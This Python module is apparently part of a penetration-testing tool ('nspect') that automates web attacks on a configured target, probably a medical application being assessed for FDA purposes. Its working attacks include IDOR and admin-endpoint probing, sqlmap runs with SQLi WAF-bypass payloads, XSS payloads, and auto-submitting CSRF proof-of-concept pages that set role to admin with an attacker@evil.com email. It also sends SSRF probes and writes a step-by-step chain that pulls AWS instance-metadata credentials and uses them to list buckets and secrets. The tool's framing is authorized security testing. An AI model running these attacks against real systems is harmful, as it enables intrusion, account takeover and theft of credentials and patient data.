"""
nspect - tasks/web.py
FDA Scope Section 2: Web Application Attacks (Tasks 2.1 – 2.7)
"""

import os
import re
from core.utils import (info, ok, warn, err, task_hdr, run, curl,
                        save, append_save, check_tool, ts)
from core.config import CFG, mark, task_dir, already_done


# ─── 2.1 IDOR / Horizontal Privilege Escalation ─────────────────────────────────
def task_2_1():
    if already_done("2.1"): ok("2.1 already done"); return
    task_hdr("2.1", "IDOR – Horizontal Privilege Escalation", "CRITICAL")
    d = task_dir("2.1")
    url = CFG.target_url
    findings = []

    # Discover API endpoints from JS / swagger
    info("Discovering API endpoints…")
    for path in ["/swagger.json", "/openapi.json", "/api/docs", "/api/v1", "/api/v2"]:
        out, _ = curl(f"{url}{path}", timeout=10, silent=True)
        if out and len(out) > 50:
            save(out, f"{d}/api_spec_{path.replace('/','_')}.json")
            ok(f"API spec found at {path}")

    # Try common IDOR patterns
    idor_paths = [
        "/api/user/1", "/api/user/2", "/api/users/1", "/api/patients/1",
        "/api/records/1", "/user/profile/1", "/api/orders/1",
        "/api/images/1", "/api/reports/1",
    ]
    for path in idor_paths:
        out1, _ = curl(f"{url}{path}", timeout=10, silent=True)
        out2, _ = curl(f"{url}{path.replace('/1', '/2')}", timeout=10, silent=True)
        if out1 and len(out1) > 20 and "unauthorized" not in out1.lower() \
                and "forbidden" not in out1.lower():
            findings.append(f"IDOR potential: {path} accessible without auth token check")
            save(f"ID=1:\n{out1}\n\nID=2:\n{out2}", f"{d}/idor_{path.replace('/','_')}.txt")
            ok(f"Possible IDOR: {path}")

    # Burp manual guide
    save(f"""# IDOR Manual Testing in Burp Suite (CRITICAL — must do manually)

SETUP:
1. Log in as User A (low-privilege) — capture session token
2. Log in as User B in a different browser — note their user/patient IDs
3. Use User A's token to access User B's resources

TEST ENDPOINTS:
GET /api/user/{{B_ID}} with User A's token → should return 403
GET /api/patients/{{B_ID}}/records with User A's token → should return 403
GET /api/reports/{{B_ID}} with User A's token → should return 403

AWS S3 IDOR:
- Patient images stored at: s3://{CFG.aws_bucket}/patients/{{patient_id}}/
- Change patient_id in URL → does app return another patient's image?

FDA EVIDENCE:
- Screenshot: request with UserA token accessing UserB resource
- Screenshot: 200 response showing UserB data (CRITICAL finding)
- Screenshot: 403 response (expected, shows control works)
""", f"{d}/idor_burp_guide.txt")

    status = "FAIL" if findings else "PARTIAL"
    mark("2.1", status, "; ".join(findings) if findings else "IDOR requires manual Burp testing",
         severity="CRITICAL", cvss=8.8)
    ok("Task 2.1 complete")


# ─── 2.2 Vertical Privilege Escalation ──────────────────────────────────────────
def task_2_2():
    if already_done("2.2"): ok("2.2 already done"); return
    task_hdr("2.2", "Vertical Privilege Escalation", "CRITICAL")
    d = task_dir("2.2")
    url = CFG.target_url
    findings = []

    # Admin endpoint discovery
    admin_paths = [
        "/admin", "/admin/users", "/admin/dashboard", "/admin/settings",
        "/api/admin", "/api/v1/admin", "/manage", "/superadmin",
        "/api/users/list", "/api/roles", "/api/permissions",
    ]
    accessible = []
    for path in admin_paths:
        out, _ = curl(f"{url}{path}", extra_args=["-o", "/dev/null", "-w", "%{http_code}"],
                      timeout=10, silent=True)
        code = out.strip().split("\n")[-1]
        if code in ("200", "301", "302"):
            accessible.append(f"{path} → {code}")
            resp, _ = curl(f"{url}{path}", timeout=10, silent=True)
            save(resp, f"{d}/admin_{path.replace('/','_')}.txt")
            findings.append(f"Admin endpoint accessible: {path} ({code})")
            ok(f"Admin endpoint found: {path}")

    save("\n".join(accessible) if accessible else "No admin endpoints exposed",
         f"{d}/admin_endpoints.txt")

    # Role manipulation in JWT if available
    if CFG.jwt:
        info("JWT-based privilege escalation test…")
        try:
            import base64, json as _json
            parts = CFG.jwt.split(".")
            if len(parts) == 3:
                pad = parts[1] + "=" * (4 - len(parts[1]) % 4)
                payload = _json.loads(base64.urlsafe_b64decode(pad.encode()))
                save(f"Current JWT payload:\n{_json.dumps(payload, indent=2)}", f"{d}/jwt_payload.txt")
                role_keys = [k for k in payload if "role" in k.lower() or "admin" in k.lower()
                             or "permission" in k.lower() or "type" in k.lower()]
                if role_keys:
                    findings.append(f"JWT contains privilege-related claims: {role_keys} — test manipulation")
                    info(f"Role-related JWT claims: {role_keys}")
        except Exception as e:
            warn(f"JWT decode failed: {e}")

    save(f"""# Vertical Privilege Escalation — Burp Testing Guide

1. ROLE ESCALATION via API:
   POST /api/user/edit  {{"user_id": <YOUR_ID>, "role": "admin"}}
   → Should fail if role changes restricted to admin only

2. FUNCTION-LEVEL AUTHORIZATION:
   Use lower-priv token on admin endpoints above
   DELETE /api/admin/users/1  with "role": "doctor" token
   → Should return 403

3. JWT MANIPULATION (if JWT used):
   Current token: {CFG.jwt[:60] if CFG.jwt else 'N/A'}...
   Modify payload: change "role":"user" → "role":"admin"
   Re-test protected endpoints

4. PARAMETER TAMPERING:
   If request includes: ?user_type=patient
   Try:                ?user_type=admin|staff|doctor|superuser
""", f"{d}/privesc_guide.txt")

    status = "FAIL" if findings else "PARTIAL"
    mark("2.2", status, "; ".join(findings) if findings else "No vertical privesc auto-detected",
         severity="CRITICAL", cvss=9.1)
    ok("Task 2.2 complete")


# ─── 2.3 API Authentication ──────────────────────────────────────────────────────
def task_2_3():
    if already_done("2.3"): ok("2.3 already done"); return
    task_hdr("2.3", "API Authentication & Authorization", "HIGH")
    d = task_dir("2.3")
    url = CFG.target_url
    findings = []

    # Test unauthenticated API access
    api_paths = [
        "/api/users", "/api/patients", "/api/records", "/api/reports",
        "/api/admin", "/api/settings", "/api/config", "/api/stats",
    ]
    unauth = []
    for path in api_paths:
        out, _ = curl(f"{url}{path}", timeout=10, silent=True)
        if out and len(out) > 20 and "unauthorized" not in out.lower() \
                and "forbidden" not in out.lower() and "login" not in out.lower():
            unauth.append(path)
            save(out, f"{d}/unauth_{path.replace('/','_')}.txt")
            findings.append(f"API endpoint accessible without auth: {path}")
            warn(f"UNAUTH API: {path}")

    # Mass assignment test
    save(f"""# API Mass Assignment Testing (Burp Suite)
# Try adding hidden fields to API requests:

PATCH /api/user/profile
Content-Type: application/json
{{"username": "test", "role": "admin", "is_admin": true, "credits": 99999}}

POST /api/register
{{"username": "hacker", "password": "test123", "role": "admin", "verified": true}}

# If server accepts extra params without error → mass assignment vulnerability
""", f"{d}/mass_assignment_guide.txt")

    # Check for unauthenticated GraphQL
    for path in ["/graphql", "/api/graphql"]:
        out, _ = curl(f"{url}{path}", extra_args=["-X", "POST",
                      "-H", "Content-Type: application/json",
                      "-d", '{"query":"{__schema{types{name}}}"}'], timeout=10, silent=True)
        if "types" in out or "queryType" in out:
            findings.append(f"GraphQL introspection enabled (unauthenticated): {path}")
            save(out, f"{d}/graphql_introspection.txt")
            warn("GraphQL introspection enabled!")

    status = "FAIL" if findings else "PASS"
    mark("2.3", status, "; ".join(findings) if findings else "API authentication adequate",
         severity="HIGH" if findings else "INFO",
         cvss=7.5 if findings else 0.0)
    ok("Task 2.3 complete")


# ─── 2.4 SQL Injection ──────────────────────────────────────────────────────────
def task_2_4():
    if already_done("2.4"): ok("2.4 already done"); return
    task_hdr("2.4", "SQL Injection", "CRITICAL")
    d = task_dir("2.4")
    url = CFG.target_url
    findings = []

    if not check_tool("sqlmap"):
        err("sqlmap not installed")
        mark("2.4", "ERROR", "sqlmap missing")
        return

    # Build auth headers for sqlmap
    auth_args = []
    if CFG.jwt:
        auth_args = ["--headers", f"Authorization: Bearer {CFG.jwt}"]
    elif CFG.session_cookie:
        auth_args = ["--cookie", CFG.session_cookie]

    # Test common GET params
    test_urls = [
        f"{url}/api/user?id=1",
        f"{url}/api/search?q=test",
        f"{url}/api/records?patient_id=1",
        f"{url}?id=1",
    ]

    for test_url in test_urls:
        sqlmap_cmd = [
            "sqlmap", "-u", test_url, "--batch", "--level=3", "--risk=2",
            "--output-dir", f"{d}/sqlmap_{test_url.split('?')[1].split('=')[0]}",
            "--random-agent", "--timeout=10",
        ] + auth_args
        out, rc = run(sqlmap_cmd, timeout=180)
        if "injectable" in out.lower() or "parameter" in out.lower() and "is vulnerable" in out.lower():
            findings.append(f"SQLi found at: {test_url}")
            ok(f"SQLi FOUND: {test_url}")

    # POST body test
    for ep in ["/api/login", "/api/search", "/api/records"]:
        req_file = f"{d}/post_req_{ep.replace('/','_')}.txt"
        save(f"""POST {ep} HTTP/1.1
Host: {CFG.target_host}
Content-Type: application/json
Authorization: Bearer {CFG.jwt if CFG.jwt else 'TOKEN_HERE'}

{{"id": "1*", "query": "test*", "patient_id": "1*"}}
""", req_file)
        sqlmap_cmd = ["sqlmap", "-r", req_file, "--batch", "--level=2", "--risk=1",
                      "--output-dir", f"{d}/sqlmap_post{ep.replace('/','_')}"]
        out, _ = run(sqlmap_cmd, timeout=120)
        if "injectable" in out.lower():
            findings.append(f"SQLi (POST) at {ep}")

    # WAF bypass payloads guide
    save("""# SQLi WAF Bypass Payloads
# Classic: ' OR '1'='1
# Comment: ' OR/**/1=1--
# Case:    ' oR '1'='1
# Hex:     ' OR 0x31=0x31--
# URL enc: %27%20OR%20%271%27%3D%271
# Double:  '' OR ''1''=''1
# Time:    '; WAITFOR DELAY '0:0:5'--  (MSSQL)
#          '; SELECT SLEEP(5)--         (MySQL)
#          '; SELECT pg_sleep(5)--      (PostgreSQL)

# sqlmap WAF bypass:
# sqlmap -u URL --tamper=space2comment,charunicodeencode,between --batch
""", f"{d}/sqli_waf_bypass.txt")

    status = "FAIL" if findings else "PASS"
    mark("2.4", status, "; ".join(findings) if findings else "No SQLi detected",
         severity="CRITICAL" if findings else "INFO",
         cvss=9.8 if findings else 0.0)
    ok("Task 2.4 complete")


# ─── 2.5 Cross-Site Scripting ───────────────────────────────────────────────────
def task_2_5():
    if already_done("2.5"): ok("2.5 already done"); return
    task_hdr("2.5", "Cross-Site Scripting (XSS)", "HIGH")
    d = task_dir("2.5")
    url = CFG.target_url
    findings = []

    # XSStrike automated scan
    xsstrike_paths = [
        "/usr/local/bin/xsstrike.py",
        "/opt/XSStrike/xsstrike.py",
        os.path.expanduser("~/tools/XSStrike/xsstrike.py"),
    ]
    xsstrike = next((p for p in xsstrike_paths if os.path.exists(p)), None)

    if xsstrike:
        for ep in [f"{url}?q=test", f"{url}/search?q=test", f"{url}/api/search?query=test"]:
            run(["python3", xsstrike, "-u", ep, "--skip", "--skip-dom"],
                outfile=f"{d}/xsstrike_{ep.split('?')[1].split('=')[0]}.txt", timeout=120)
    else:
        warn("XSStrike not found — using manual payloads")

    # Manual payload test
    xss_payloads = [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "<svg onload=alert(1)>",
        '"><script>alert(1)</script>',
        "' onmouseover='alert(1)",
    ]
    for ep in ["/search", "/api/search", "/comment", "/api/feedback"]:
        for payload in xss_payloads[:3]:  # quick test first 3
            out, _ = curl(f"{url}{ep}?q={payload}", timeout=10, silent=True)
            if payload in out or "alert(1)" in out:
                findings.append(f"Reflected XSS at {ep} with payload: {payload}")
                save(out, f"{d}/xss_reflected_{ep.replace('/','_')}.txt")
                warn(f"XSS FOUND: {ep}")
                break

    # DOM XSS scan with nuclei
    if check_tool("nuclei"):
        run(["nuclei", "-u", url, "-t", "vulnerabilities/xss",
             "-o", f"{d}/nuclei_xss.txt", "-silent"], timeout=120)

    save("""# XSS Manual Testing Guide (Burp Suite)
# 1. Reflected XSS: inject in query params, headers, search fields
# 2. Stored XSS: inject in profile name, comments, medical notes fields
# 3. DOM XSS: look for document.write, innerHTML, eval in JS files
#    grep for: innerHTML|document.write|eval|setTimeout in page JS
#
# Burp Intruder: use XSS payload list from seclists
# /usr/share/seclists/Fuzzing/XSS/XSS-Jhaddix.txt
#
# CSP bypass check: look for unsafe-inline or data: in CSP header
# curl -I URL | grep content-security-policy
""", f"{d}/xss_manual_guide.txt")

    status = "FAIL" if findings else "PASS"
    mark("2.5", status, "; ".join(findings) if findings else "No XSS detected",
         severity="HIGH" if findings else "INFO",
         cvss=6.1 if findings else 0.0)
    ok("Task 2.5 complete")


# ─── 2.6 CSRF ───────────────────────────────────────────────────────────────────
def task_2_6():
    if already_done("2.6"): ok("2.6 already done"); return
    task_hdr("2.6", "Cross-Site Request Forgery (CSRF)", "HIGH")
    d = task_dir("2.6")
    url = CFG.target_url
    findings = []

    # Check for CSRF token in forms
    page, _ = curl(url, timeout=20, silent=True)
    csrf_present = bool(re.search(r'csrf|_token|xsrf', page, re.IGNORECASE))
    info(f"CSRF token in page: {csrf_present}")

    # Check CORS policy (enables CSRF via XHR)
    cross_out, _ = curl(url, extra_args=["-I", "-H", "Origin: https://attacker.com"], timeout=15, silent=True)
    if "access-control-allow-origin: https://attacker.com" in cross_out.lower() \
            or "access-control-allow-origin: *" in cross_out.lower():
        findings.append("CORS allows cross-origin requests — CSRF via XHR possible")

    # SameSite check
    resp_hdrs, _ = curl(url, extra_args=["-I"], timeout=15, silent=True)
    set_cookies = re.findall(r'(?i)set-cookie:[^\r\n]+', resp_hdrs)
    for c in set_cookies:
        if "samesite=strict" not in c.lower() and "samesite=lax" not in c.lower():
            findings.append(f"Cookie without SameSite=Strict/Lax: {c[:80]}")

    # Generate CSRF PoC HTML
    csrf_html = f"""<!DOCTYPE html>
<html>
<head><title>CSRF PoC — nspect</title></head>
<body onload="document.forms[0].submit()">
  <h1>CSRF Proof of Concept</h1>
  <p>This page auto-submits a form to {url}/api/user/update</p>
  <form action="{url}/api/user/update" method="POST">
    <input type="hidden" name="email" value="attacker@evil.com"/>
    <input type="hidden" name="role" value="admin"/>
    <!-- Add real params from target form here -->
  </form>
  <p>If the target is vulnerable, the victim's account was modified on page load.</p>
</body>
</html>"""
    save(csrf_html, f"{d}/csrf_poc.html")
    ok(f"CSRF PoC saved → {d}/csrf_poc.html")

    # JSON CSRF test
    json_csrf = f"""<!-- JSON CSRF test — works if server accepts text/plain fetches -->
<html>
<body>
<script>
fetch('{url}/api/user/update', {{
  method: 'POST',
  credentials: 'include',
  headers: {{'Content-Type': 'text/plain'}},  // bypass CORS preflight
  body: '{{"role":"admin","email":"attacker@evil.com"}}'
}});
</script>
</body>
</html>"""
    save(json_csrf, f"{d}/csrf_json_poc.html")

    status = "FAIL" if findings else "PARTIAL"
    mark("2.6", status, "; ".join(findings) if findings else "CSRF protection requires manual verification",
         severity="HIGH" if findings else "MEDIUM",
         cvss=6.5 if findings else 0.0)
    ok("Task 2.6 complete")


# ─── 2.7 SSRF ───────────────────────────────────────────────────────────────────
def task_2_7():
    if already_done("2.7"): ok("2.7 already done"); return
    task_hdr("2.7", "Server-Side Request Forgery (SSRF)", "MEDIUM")
    d = task_dir("2.7")
    url = CFG.target_url
    findings = []

    # SSRF payloads — test against known SSRF-prone endpoints
    ssrf_targets = [
        "http://169.254.169.254/",                      # AWS IMDS v1
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/user-data",
        "http://metadata.google.internal/",              # GCP
        "http://100.100.100.200/",                       # Alibaba Cloud
        "http://127.0.0.1/",
        "http://localhost/",
        "http://0.0.0.0/",
        "http://[::1]/",
    ]

    ssrf_params = ["url", "uri", "endpoint", "redirect", "fetch",
                   "image", "proxy", "load", "src", "dest", "href"]

    # Try GET params
    for param in ssrf_params:
        for s_target in ssrf_targets[:3]:  # check 3 most critical
            test_url = f"{url}/api/fetch?{param}={s_target}"
            out, _ = curl(test_url, timeout=8, silent=True)
            if any(indicator in out for indicator in
                   ["ami-id", "instance-id", "iam", "169.254", "meta-data",
                    "security-credentials", "user-data"]):
                findings.append(f"SSRF → IMDS via {param}={s_target}")
                CFG.imds_creds["ssrf_endpoint"] = test_url
                save(out, f"{d}/ssrf_imds_{param}.txt")
                warn(f"SSRF IMDS FOUND! {test_url}")

    # Try POST body SSRF
    for ep in ["/api/fetch", "/api/proxy", "/api/image", "/api/webhook"]:
        for s_target in ssrf_targets[:2]:
            payload = f'{{"url":"{s_target}"}}'
            out, _ = curl(f"{url}{ep}", extra_args=["-X", "POST",
                          "-H", "Content-Type: application/json", "-d", payload],
                          timeout=8, silent=True)
            if "ami-id" in out or "instance-id" in out or "iam" in out:
                findings.append(f"SSRF (POST) at {ep} → IMDS!")
                save(out, f"{d}/ssrf_post_{ep.replace('/','_')}.txt")
                warn(f"SSRF POST IMDS FOUND: {ep}")

    # SSRF exploitation chain guide
    save(f"""# SSRF → AWS IMDS → Credential Theft Chain
# This is the most critical SSRF scenario on AWS (Capital One 2019 attack)

STEP 1: Confirm SSRF
GET {url}/api/fetch?url=http://169.254.169.254/
Expected: Returns EC2 metadata if vulnerable

STEP 2: Get IAM role name
GET {url}/api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
Expected: Returns role name (e.g. "EC2InstanceRole")

STEP 3: Get temporary AWS credentials
GET {url}/api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/EC2InstanceRole
Returns: AccessKeyId, SecretAccessKey, Token (valid ~6 hours)

STEP 4: Use stolen credentials
export AWS_ACCESS_KEY_ID="<AccessKeyId>"
export AWS_SECRET_ACCESS_KEY="<SecretAccessKey>"
export AWS_SESSION_TOKEN="<Token>"
aws sts get-caller-identity    # confirm identity
aws s3 ls                      # list buckets
aws secretsmanager list-secrets --region {CFG.aws_region}

STEP 5: For IMDSv2 (requires 2 requests — harder via SSRF):
# First request (PUT): get session token
curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"
# Second request (GET): use token
curl -H "X-aws-ec2-metadata-token: TOKEN" http://169.254.169.254/latest/meta-data/
""", f"{d}/ssrf_imds_chain.txt")

    status = "FAIL" if findings else "PASS"
    mark("2.7", status, "; ".join(findings) if findings else "No SSRF detected",
         severity="CRITICAL" if "IMDS" in " ".join(findings) else "MEDIUM",
         cvss=10.0 if "IMDS" in " ".join(findings) else 5.8)
    ok("Task 2.7 complete")


# ─── Exports ────────────────────────────────────────────────────────────────────
WEB_TASKS = {
    "2.1": task_2_1,
    "2.2": task_2_2,
    "2.3": task_2_3,
    "2.4": task_2_4,
    "2.5": task_2_5,
    "2.6": task_2_6,
    "2.7": task_2_7,
}
